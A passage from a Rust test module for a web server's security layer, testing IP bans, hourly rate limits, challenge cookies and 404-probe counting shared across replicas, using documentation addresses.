        assert!(learn("learn.test", rule, client, 365 * 24 * 3600, 0));
        assert!((590..=600).contains(&left(client).unwrap()));
        let other = ip("203.0.113.78");
        assert!(learn("learn.test", rule, other, u64::MAX, 0));
        assert!((590..=600).contains(&left(other).unwrap()));
        // Nor is a client that the rules of the site leave alone.
        assert!(!learn("learn.test", rule, ip("10.1.2.3"), 60, 0));
        assert_eq!(left(ip("10.1.2.3")), None);

        assert_eq!(forget(client), 1);
        assert!(s.banned(client).is_none());
        assert_eq!(forget(other), 1);
    }

    /// The first cookie that is let in from a banned address is news for
    /// the other replicas, which keep their door open to the address from
    /// then on. Those after it are not.
    #[test]
    fn the_first_cookie_is_news_for_the_other_replicas() {
        let rule = "ban for 10m after 2 failures";
        let s = security("cleared-news.test", &format!(" {rule}"));
        let mut heard = news();
        let client = ip("203.0.113.95");
        let mut mine = || {
            let mut told = Vec::new();
            loop {
                match heard.try_recv() {
                    Ok(News::Cleared {
                        site,
                        rule,
                        client: c,
                        seconds,
                    }) if c == client => told.push((site, rule, seconds)),
                    // Other tests have news as well, more than is kept at
                    // times: what is still there is read on.
                    Ok(_) | Err(tokio::sync::broadcast::error::TryRecvError::Lagged(_)) => {}
                    Err(_) => return told,
                }
            }
        };
        s.failed(client);
        s.failed(client);
        let until = s.challenged(client).unwrap();
        let cookie = |n: u32| crate::challenge::tests::work(client, until, &format!("{n:032x}"));
        assert!(mine().is_empty());
        s.cleared(client, &cookie(0)).unwrap();
        let told = mine();
        assert_eq!(told.len(), 1, "{told:?}");
        assert_eq!(
            (told[0].0.as_str(), told[0].1.as_str()),
            ("cleared-news.test", rule)
        );
        assert!((590..=600).contains(&told[0].2), "{told:?}");
        // The same again, and another browser behind the address.
        s.cleared(client, &cookie(0)).unwrap();
        s.cleared(client, &cookie(1)).unwrap();
        assert!(mine().is_empty());
    }

    #[test]
    fn bans_are_news_for_the_other_replicas() {
        let rule = "ban for 10m after 2 failures";
        let s = security("news.test", &format!(" {rule}"));
        let mut heard = news();
        let client = ip("203.0.113.90");
        // Other tests ban and lift as well: only this client's news counts.
        let mut mine = || loop {
            match heard.try_recv() {
                Ok(News::Banned {
                    client: c,
                    site,
                    rule,
                    seconds,
                    ..
                }) if c == client => {
                    return Some(format!("banned on {site} for {seconds}s ({rule})"));
                }
                Ok(News::Lifted { client: c }) if c == client => return Some("lifted".into()),
                Ok(_) => {}
                Err(_) => return None,
            }
        };
        s.failed(client);
        assert_eq!(mine(), None);
        s.failed(client);
        assert_eq!(
            mine().unwrap(),
            format!("banned on news.test for 600s ({rule})")
        );
        // What comes from another replica is not passed on again.
        assert!(!learn("news.test", rule, client, 60, 0));
        assert!(learn("news.test", rule, ip("203.0.113.91"), 60, 0));
        assert_eq!(forget(ip("203.0.113.91")), 1);
        assert_eq!(mine(), None);
        // Lifting it here is news; lifting what is not there is not.
        assert_eq!(unban(client), 1);
        assert_eq!(mine().unwrap(), "lifted");
        assert_eq!(unban(client), 0);
        assert_eq!(mine(), None);
    }

    #[test]
    fn windows_hold_what_other_replicas_counted() {
        let mut w = Window::default();
        w.roll(5);
        assert!(w.only_heard());
        w.current = 4;
        w.add_elsewhere(6, 2);
        assert!(!w.only_heard());
        // Both count alike, and age alike.
        assert_eq!(w.recent(0.5), 4.0 + 6.0 + 1.0);
        w.roll(6);
        assert_eq!(w.recent(0.5), 5.0);
        assert_eq!(w.elsewhere, [0, 6]);
        w.roll(8);
        assert_eq!(w.recent(0.0), 0.0);
        assert!(w.only_heard());
        // What was counted here, as of a window that it has not been
        // brought to yet, or is past already.
        let mut w = Window::default();
        w.roll(5);
        (w.current, w.previous) = (3, 1);
        assert_eq!(w.here(5), (5, 3, 1));
        assert_eq!(w.here(6), (6, 0, 3));
        assert_eq!(w.here(7), (7, 0, 0));
        assert_eq!(w.here(4), (5, 3, 1));
    }

    /// A request reads the time before it waits for its client's lock, so
    /// one may come to a window that another, a moment later, has already
    /// brought to the next: that is no reason to forget what was counted.
    #[test]
    fn a_window_is_not_taken_back_by_a_request_of_the_one_before() {
        let mut w = Window::default();
        w.roll(5);
        w.current = 3;
        w.add_elsewhere(2, 0);
        w.roll(6);
        // The late one is of the moment the new window began.
        assert_eq!(w.roll_at(5, 0.999), 0.0);
        assert_eq!((w.index, w.current, w.previous), (6, 0, 3));
        assert_eq!(w.elsewhere, [0, 2]);
        assert_eq!(w.recent(0.0), 5.0);
        w.current += 1;
        w.roll(6);
        assert_eq!((w.index, w.current, w.previous), (6, 1, 3));
        assert_eq!(w.roll_at(6, 0.5), 0.5);
        // What another replica says of the window before goes there, and
        // of one older than that nowhere.
        w.heard_at(5, 4, 1);
        assert_eq!(w.elsewhere, [0, 6]);
        w.heard_at(4, 7, 7);
        assert_eq!(w.elsewhere, [0, 6]);
        w.heard_at(6, 1, 2);
        assert_eq!(w.elsewhere, [1, 8]);
        // The next window takes up this one, as ever.
        w.roll(7);
        assert_eq!((w.current, w.previous, w.elsewhere), (0, 1, [0, 1]));
    }

    #[test]
    fn what_is_close_to_a_limit_is_told_at_once() {
        let mut w = Window::default();
        w.roll(5);
        // Far from a limit of 100, a request is told with the rest...
        w.current = 1;
        assert!(!w.pressing(0.0, 100, 4));
        // ...and a burst at once: four replicas that each let 20 through
        // without a word would have used the limit up between them.
        w.current = 19;
        assert!(!w.pressing(0.0, 100, 4));
        w.current = 20;
        assert!(w.pressing(0.0, 100, 4));
        // Once the others know, it takes as much again of what is left.
        w.told = 20;
        w.current = 30;
        assert!(!w.pressing(0.0, 100, 4));
        w.current = 36;
        assert!(w.pressing(0.0, 100, 4));
        // Close to the limit every request is told at once, whoever
        // counted the rest, and so is the one that reaches it.
        w.told = 36;
        w.add_elsewhere(59, 0);
        w.current = 37;
        assert!(w.pressing(0.0, 100, 4));
        w.told = 37;
        assert!(!w.pressing(0.0, 100, 4));
        // What the window before holds counts for less as time goes on.
        w.add_elsewhere(0, 8);
        w.current = 38;
        assert!(w.pressing(0.5, 100, 2));
        assert!(!w.pressing(0.9, 100, 2));
        // A new window starts with nothing told.
        w.roll(6);
        assert_eq!((w.current, w.told), (0, 0));
        // A replica that tells nobody has nobody to hurry for.
        w.current = 100;
        assert!(!w.pressing(0.0, 100, 1) && !w.pressing(0.0, 100, 0));
        assert!(w.pressing(0.0, 100, 2));
    }

    #[test]
    fn what_a_replica_says_only_ever_moves_on() {
        let client = ip("203.0.113.5");
        let says = |index, era, current, previous| Count {
            client,
            index,
            era,
            current,
            previous,
        };
        let mut said = Said::default();
        // The first word is all news.
        assert_eq!(said.more(&says(100, 0, 3, 2)), (3, 2));
        // The same again is none, and more is as much as it is more.
        assert_eq!(said.more(&says(100, 0, 3, 2)), (0, 0));
        assert_eq!(said.more(&says(100, 0, 7, 2)), (4, 0));
        // What it said before that, and comes late, changes nothing.
        assert_eq!(said.more(&says(100, 0, 5, 1)), (0, 0));
        assert_eq!(said.more(&says(99, 0, 50, 50)), (0, 0));
        let known = Said {
            index: 100,
            era: 0,
            current: 7,
            previous: 2,
        };
        assert_eq!(said, known);
        // On to its next window: what it last said of the one before is
        // known, and the rest of that one is news.
        assert_eq!(said.more(&says(101, 0, 1, 9)), (1, 2));
        // After a window that it said nothing in, all of it is.
        assert_eq!(said.more(&says(103, 0, 4, 6)), (4, 6));
        // A count that started over is news from the start, and the one
        // before it, heard of again, is none.
        assert_eq!(said.more(&says(103, 2, 0, 0)), (0, 0));
        assert_eq!(said.more(&says(103, 2, 1, 0)), (1, 0));
        assert_eq!(said.more(&says(103, 0, 9, 9)), (0, 0));
        // Started over, and on to the next window with it.
        assert_eq!(said.more(&says(104, 3, 2, 5)), (2, 5));
        // No number is too large to take.
        assert_eq!(
            said.more(&says(u64::MAX, u32::MAX, u32::MAX, u32::MAX)),
            (u32::MAX, u32::MAX)
        );
        assert_eq!(said.more(&says(0, 0, 1, 1)), (0, 0));
    }

    #[test]
    fn requests_let_through_by_other_replicas_count() {
        let rule = "rate_limit 5/h";
        let s = security("shared-limit.test", &format!(" {rule}"));
        let home = request("GET", "/");
        let said = |client: IpAddr, current: u32| Counted {
            site: "shared-limit.test".into(),
            rule: rule.into(),
            counts: vec![Count {
                client,
                index: position(now(), 3_600_000).0,
                era: 0,
                current,
                previous: 0,
            }],
            ..Counted::default()
        };
        // One replica that is heard, and another.
        let (mut one, mut another) = (Heard::default(), Heard::default());

        // One request here, three elsewhere: one more, and that was five.
        let client = ip("203.0.113.60");
        assert!(s.limited(&home, client).is_none());
        one.take(&said(client, 3));
        assert!(s.limited(&home, client).is_none());
        let hit = s.limited(&home, client).unwrap();
        assert!(hit.refused);
        assert_eq!((hit.what, hit.rule), ("limited", rule));

        // A client that used its five up elsewhere gets none here, where it
        // was never seen.
        let unseen = ip("203.0.113.61");
        one.take(&said(unseen, 5));
        assert!(s.limited(&home, unseen).is_some());

        // What a replica says twice counts once, and what two replicas say
        // counts for both.
        let third = ip("203.0.113.62");
        one.take(&said(third, 2));
        one.take(&said(third, 2));
        one.take(&said(third, 1));
        another.take(&said(third, 2));
        assert!(s.limited(&home, third).is_none());
        assert!(s.limited(&home, third).is_some());

        // A rule that this replica does not have is none of its business.
        let mut elsewhere = said(ip("203.0.113.63"), 5);
        elsewhere.rule = "rate_limit 9/h".into();
        one.take(&elsewhere);
        elsewhere.failures = true;
        one.take(&elsewhere);
        assert!(s.limited(&home, ip("203.0.113.63")).is_none());
        // Nor is anything told while the counts are not shared.
        assert!(counts().is_empty() && untold().is_empty());
    }

    #[test]
    fn what_is_counted_here_is_told_once() {
        SHARED_HERE.set(true);
        let counter = Counter {
            window: 60_000,
            clients: Table::new(),
        };
        let (a, b) = (ip("203.0.113.1"), ip("2001:db8:1:2::"));
        let at = 600_000;
        let told = |all: bool, index: u64| {
            let mut to = Counted::default();
            counter.clients.say(all, index, &mut to);
            to.counts.sort_by_key(|count| count.client);
            to.counts
        };
        let count = |client: IpAddr, index: u64, current: u32, previous: u32| Count {
            client,
            index,
            era: 0,
            current,
            previous,
        };
        assert!(told(false, 10).is_empty());
        for _ in 0..3 {
            assert!(counter.admit(a, at, 5));
        }
        assert!(counter.admit(b, at, 5));
        // Once for each client, however often it was counted, and all of
        // what was counted for it.
        assert_eq!(told(false, 10), [count(a, 10, 3, 0), count(b, 10, 1, 0)]);
        assert!(told(false, 10).is_empty());
        // What others counted is not this replica's to tell, and a request
        // that is refused is not counted.
        counter.heard(a, 1, 0, at);
        assert!(told(false, 10).is_empty());
        assert!(counter.admit(a, at, 5));
        assert!(!counter.admit(a, at, 5));
        assert_eq!(told(false, 10), [count(a, 10, 4, 0)]);
        // Everything, for a replica that knows nothing of it: as it stands
        // in the present window, for as long as it matters.
        assert_eq!(told(true, 10), [count(a, 10, 4, 0), count(b, 10, 1, 0)]);
        assert_eq!(told(true, 11), [count(a, 11, 0, 4), count(b, 11, 0, 1)]);
        assert!(told(true, 12).is_empty());
        // Where the counts are not shared, nothing is noted.
        SHARED_HERE.set(false);
        assert!(counter.admit(b, at, 5));
        assert!(told(false, 10).is_empty());
    }

    #[test]
    fn failures_at_other_replicas_count_towards_a_ban() {
        SHARED_HERE.set(true);
        let rule = "ban for 10m after 4 failures";
        let s = security("shared-ban.test", &format!(" {rule}"));
        let bans = &s.ban.as_ref().unwrap().bans;
        let index = || position(now(), 600_000).0;
        let client = ip("203.0.113.70");
        let told = || {
            let mut to = Counted::default();
            bans.clients.say(false, index(), &mut to);
            to.counts
        };
        let said = |era: u32, current: u32| Counted {
            site: "shared-ban.test".into(),
            rule: rule.into(),
            failures: true,
            counts: vec![Count {
                client,
                index: index(),
                era,
                current,
                previous: 0,
            }],
            probed: vec![[0; PROBES]],
        };
        let elsewhere = || {
            bans.clients.shard(client).clients[&client]
                .failures
                .elsewhere
        };
        let mut heard = Heard::default();

        // Three failures elsewhere ban nobody here, and are not this
        // replica's to tell...
        heard.take(&said(1, 3));
        assert!(s.banned(client).is_none());
        assert_eq!(elsewhere(), [3, 0]);
        assert!(told().is_empty());
        // ...but the next one that is seen here is the fourth.
        s.failed(client);
        assert!(s.banned(client).is_some());
        // The others are told that the count here started over, with
        // nothing in it.
        let started_over = told();
        assert_eq!(started_over.len(), 1);
        let first = started_over[0];
        assert_eq!((first.current, first.previous), (0, 0));
        assert!(first.era > 1);
        // A failure that another replica counted before it heard of the
        // ban does not count towards the next one.
        heard.take(&said(1, 4));
        assert_eq!(elsewhere(), [0, 0]);

        // The ban is lifted. The other replica started over as well, and
        // both count on from nothing.
        assert_eq!(forget(client), 1);
        heard.take(&said(2, 1));
        s.failed(client);
        s.failed(client);
        assert!(s.banned(client).is_none());
        let counted = told();
        assert_eq!((counted[0].current, counted.len()), (2, 1));
        assert!(counted[0].era > first.era);
        s.failed(client);
        assert!(s.banned(client).is_some());

        // A ban that another replica reports ends the count here too, and
        // the others are told if they heard of any of it.
        let other = ip("203.0.113.72");
        s.failed(other);
        assert_eq!(told().iter().filter(|c| c.client == other).count(), 1);
        assert!(learn("shared-ban.test", rule, other, 60, 0));
        let over: Vec<_> = told().into_iter().filter(|c| c.client == other).collect();
        assert_eq!((over.len(), over[0].current), (1, 0));
        // One that was never counted here is nothing to tell anyone.
        assert!(learn("shared-ban.test", rule, ip("203.0.113.73"), 60, 0));
        assert!(told().is_empty());
        for banned in [client, other, ip("203.0.113.73")] {
            assert_eq!(forget(banned), 1);
        }
        SHARED_HERE.set(false);
    }

    #[test]
    fn a_path_probed_at_another_replica_is_not_new_here() {
        let s = security("shared-probe.test", " protect");
        let ban = s.ban.as_ref().unwrap();
        let client = ip("203.0.113.74");
        let path = "/old/index.php";
        let mut probed = [0; PROBES];
        probed[0] = protect::fingerprint(path);
        let said = Counted {
            site: "shared-probe.test".into(),
            rule: ban.text.clone(),
            failures: true,
            counts: vec![Count {
                client,
                index: position(now(), ban.window).0,
                era: 1,
                current: 1,
                previous: 0,
            }],
            probed: vec![probed],
        };
        Heard::default().take(&said);
        // Asked for here as well, it is the same missing thing: it was
        // counted once, by the replica that saw it first.
        let probe = |path: &str| {
            s.answered(&request("GET", path), path, 404, Some(client), None)
                .map(|hit| hit.what)
        };
        assert_eq!(probe(path), None);
        // Another path is another probe.
        assert_eq!(probe("/wp-login.php"), Some("struck"));
        let failures = ban.bans.clients.shard(client).clients[&client].failures;
        assert_eq!((failures.current, failures.elsewhere), (1, [1, 0]));
    }

    #[test]
    fn what_is_seen_here_comes_before_what_is_heard() {
        // A shard full of clients that other replicas told of: most of
        // them once, every fourth often.
        let told = |n: u32| if n.is_multiple_of(4) { 30 } else { 1 };
        let full = |index: u64| -> HashMap<IpAddr, Window> {
            let clients = (0..MAX_CLIENTS as u32).map(|n| {
                let mut heard = Window::default();
                heard.roll(index);
                heard.add_elsewhere(told(n), 0);
                (IpAddr::V4(n.into()), heard)
            });
            clients.collect()
        };
        let often = |map: &HashMap<IpAddr, Window>| {
            let often = map.values().filter(|window| window.elsewhere[0] == 30);
            often.count()
        };
        let (new, known, at) = (ip("203.0.113.1"), IpAddr::V4(7.into()), 600_000);
        let mut no_room = [0, 0];

        // Another one that a replica tells of gets in, and those go for it
        // that the least was said of.
        let mut map = full(10);
        assert!(entry(&mut map, &mut no_room, new, at, 10, true).is_some());
        assert_eq!(map.len(), MAX_CLIENTS - MAKE_ROOM + 1);
        assert_eq!(often(&map), MAX_CLIENTS / 4);
        // What is too old to matter all goes for it, as it would for a
        // client that is seen here.
        let mut map = full(10);
        assert!(entry(&mut map, &mut no_room, new, at, 12, true).is_some());
        assert_eq!(map.len(), 1);

        // For a client that is seen here, all that was only heard of goes,
        // unless it is about a client that was seen here too.
        let mut map = full(10);
        map.get_mut(&known).unwrap().current = 1;
        assert!(entry(&mut map, &mut no_room, new, at, 10, false).is_some());
        assert_eq!(map.len(), 2);
        assert!(map.contains_key(&known));
        assert_eq!(no_room, [0, 0]);

        // But nothing that was counted here goes for what another replica
        // says: there is no room for that then, and nobody looks for some
        // again for a moment.
        let mut map = full(10);
        for window in map.values_mut() {
            window.current = 1;
        }
        assert!(entry(&mut map, &mut no_room, new, at, 10, true).is_none());
        assert!(entry(&mut map, &mut no_room, known, at, 10, true).is_some());
        assert_eq!(map.len(), MAX_CLIENTS);
        assert_eq!(no_room, [0, at + NO_ROOM]);
        // A client that is seen here still finds room, by the usual rule.
        assert!(entry(&mut map, &mut no_room, new, at, 10, false).is_some());
        assert_eq!(map.len(), MAX_CLIENTS - MAKE_ROOM + 1);
        assert_eq!(often(&map), MAX_CLIENTS / 4);
    }

    #[test]
    fn what_found_no_room_is_not_lost() {
        let rule = "rate_limit 5/h";
        let s = security("no-room.test", &format!(" {rule}"));
        let counter = &s.limits[0].counter;
        let client = ip("203.0.113.80");
        let index = position(now(), 3_600_000).0;
        let said = |current: u32| Counted {
            site: "no-room.test".into(),
            rule: rule.into(),
            counts: vec![Count {
                client,
                index,
                era: 0,
                current,
                previous: 0,
            }],
            ..Counted::default()
        };
        // The part of the table that the client belongs in is full of
        // clients that were seen here.
        {
            let mut shard = counter.clients.shard(client);
            for n in 0..MAX_CLIENTS as u32 {
                let mut seen = Window::default();
                seen.roll(index);
                seen.current = 1;
                shard.clients.insert(IpAddr::V4(n.into()), seen);
            }
        }
        let mut heard = Heard::default();
        let key = (false, "no-room.test".to_string(), rule.to_string());
        // What another replica says of the client finds no room, and is
        // then as good as not said.
        heard.take(&said(4));
        assert!(!heard.rules[&key].clients.contains_key(&client));
        assert!(!counter.clients.shard(client).clients.contains_key(&client));
        // Once there is room, the next that it says is all news: nothing
        // of what it counted is missing.
        {
            let mut shard = counter.clients.shard(client);
            shard.clients.clear();
            shard.no_room = [0, 0];
        }
        heard.take(&said(5));
        assert_eq!(heard.rules[&key].clients[&client].current, 5);
        let home = request("GET", "/");
        assert!(s.limited(&home, client).is_some());
    }

    #[test]
    fn what_a_replica_said_is_not_kept_for_ever() {
        let rule = "rate_limit 5/s";
        let _kept = security("heard.test", &format!(" {rule}"));
        let index = position(now(), 1000).0;
        let said = |index: u64, clients: std::ops::Range<u32>| Counted {
            site: "heard.test".into(),
            rule: rule.into(),
            counts: clients
                .map(|n| Count {
                    client: IpAddr::V4((0xCB00_7100 + n).into()),
                    index,
                    era: 0,
                    current: 1,
                    previous: 0,
                })
                .collect(),
            ..Counted::default()
        };
        let mut heard = Heard::default();
        heard.take(&said(index, 0..50));
        let key = (false, "heard.test".to_string(), rule.to_string());
        assert_eq!(heard.rules[&key].clients.len(), 50);
        // Once it speaks of a later window, what it said two windows ago
        // is of no use.
        heard.take(&said(index + 1, 0..10));
        assert_eq!(heard.rules[&key].clients.len(), 50);
        heard.take(&said(index + 2, 0..3));
        assert_eq!(heard.rules[&key].clients.len(), 10);
        // And once it has said nothing of the rule for long enough, none
        // of it is.
        assert!(!heard.tidy());
        heard.rules.get_mut(&key).unwrap().at = Instant::now() - Duration::from_secs(13);
        assert!(heard.tidy());

        // What follows holds clients to what was counted within one hour,
        // and reads the clock at every step: begun as that hour ends, a
        // count would be taken in before the hour turns and the client
        // asked about after it, when the same count weighs a little less
        // than the limit. So it begins once the hour has turned.
        let left = 3_600_000 - now() % 3_600_000;
        if left < 30_000 {
            std::thread::sleep(Duration::from_millis(left + 1));
        }

        // Nor of more clients than a table holds, and of fewer the less was
        // counted for them. Of many clients that each asked once, half a
        // list is kept; what the replica says of the rest is not taken in,
        // so it cannot be taken in twice.
        let rule = "rate_limit 5/h";
        let s = security("heard-many.test", &format!(" {rule}"));
        let client = |n: usize| IpAddr::V4((0x0B00_0000 + n as u32).into());
        let said = |clients: std::ops::Range<usize>, current: u32| Counted {
            site: "heard-many.test".into(),
            rule: rule.into(),
            counts: clients
                .map(|n| Count {
                    client: client(n),
                    index: position(now(), 3_600_000).0,
                    era: 0,
                    current,
                    previous: 0,
                })
                .collect(),
            ..Counted::default()
        };
        let once = said(0..MAX_HEARD, 1);
        heard.take(&once);
        heard.take(&once);
        let key = (false, "heard-many.test".to_string(), rule.to_string());
        assert_eq!(heard.rules[&key].clients.len(), MAX_HEARD / 2 + 1);
        // One that used its limit up still gets on the list, and is held to
        // it here; so does one of the many, once it has asked for more.
        let home = request("GET", "/");
        heard.take(&said(MAX_HEARD + 1..MAX_HEARD + 2, 5));
        assert!(s.limited(&home, client(MAX_HEARD + 1)).is_some());
        assert!(s.limited(&home, client(MAX_HEARD - 1)).is_none());
        heard.take(&said(MAX_HEARD - 1..MAX_HEARD, 5));
        assert!(s.limited(&home, client(MAX_HEARD - 1)).is_some());
        assert_eq!(heard.rules[&key].clients.len(), MAX_HEARD / 2 + 3);
        // The fuller the list, the more it takes, and a full list takes
        // nobody new at all.
        heard.take(&said(2 * MAX_HEARD..4 * MAX_HEARD, u32::MAX));
        assert_eq!(heard.rules[&key].clients.len(), MAX_HEARD);
        let of = &heard.rules[&key];
        assert_eq!(of.needed(), u64::MAX);
        // Those who asked once are all still on it.
        let once = of.clients.values().filter(|said| said.current == 1);
        assert_eq!(once.count(), MAX_HEARD / 2 + 1);
        // Two windows on, all of that is in the way of nothing: what the
        // replica says of a client that it never spoke of is taken in,
        // though none of the others was heard of again.
        let mut later = said(MAX_HEARD + 2..MAX_HEARD + 3, 5);
        later.counts[0].index += 2;
        heard.take(&later);
        assert_eq!(heard.rules[&key].clients.len(), 1);
        assert!(s.limited(&home, client(MAX_HEARD + 2)).is_some());
    }

    #[test]
    fn ban_options() {
        let s = security(
            "ban-count.test",
            " ban for 1h after 1 failures in 5m count {\n  status 404\n }",
        );
        let client = ip("2001:db8::1");
        assert!(s.failure(404) && !s.failure(401));
        s.failed(client);
        // Counted only, and the whole /64 with it.
        let hit = s.banned(ip("2001:db8::2")).unwrap();
        assert!(!hit.refused);
        assert_eq!(hit.what, "would_ban");
    }
}
